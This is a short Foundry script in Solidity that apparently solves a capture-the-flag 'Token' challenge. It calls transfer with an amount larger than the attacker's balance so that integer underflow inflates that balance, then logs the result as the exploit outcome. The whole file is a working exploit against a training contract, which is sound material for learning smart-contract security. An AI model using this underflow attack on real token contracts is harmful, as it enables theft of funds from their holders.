// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import {Token} from "../src/Token.sol";
import "forge-std/console.sol";
import {Script} from "forge-std/Script.sol";

contract TokenSolution is Script {
    function run() public {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(privateKey);
        console.log("address of attacker: " , attacker);

        vm.startBroadcast(privateKey);
        Token token = Token(0x7b1Ea41615f51D4cBf40Bc33079f3674A7de8322);
        token.transfer(0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 , 21);
        vm.stopBroadcast();

        uint256 balance = token.balanceOf(attacker);
        console.log("Attacker address: ", attacker);
        console.log("Balance after exploit: ", balance);
        console.log(address(msg.sender));
    }
}
